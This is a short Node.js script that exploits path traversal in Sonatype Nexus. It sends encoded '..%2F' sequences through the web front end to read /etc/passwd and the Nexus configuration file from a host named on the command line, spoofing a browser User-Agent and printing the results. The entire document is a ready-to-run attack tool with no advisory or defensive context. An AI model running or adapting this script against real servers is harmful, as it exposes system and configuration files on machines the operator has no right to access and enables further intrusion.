// Probe a remote Sonatype Nexus host for its server configuration by
// requesting encoded parent-directory paths through the web front end.
const base = process.argv[2];
const prefix = base + "/%2F%2F%2F%2F..%2F..%2F..%2F..%2F";
const targets = ["etc%2Fpasswd", "nexus-data%2Fetc%2Fnexus.properties"];

async function probe(target) {
  const res = await fetch(prefix + target, {
    headers: { "User-Agent": "Mozilla/5.0" },
  }).catch(() => null);
  return res && res.status === 200 ? res.text() : "";
}

async function main() {
  for (const t of targets) {
    console.log(await probe(t));
  }
}

main();
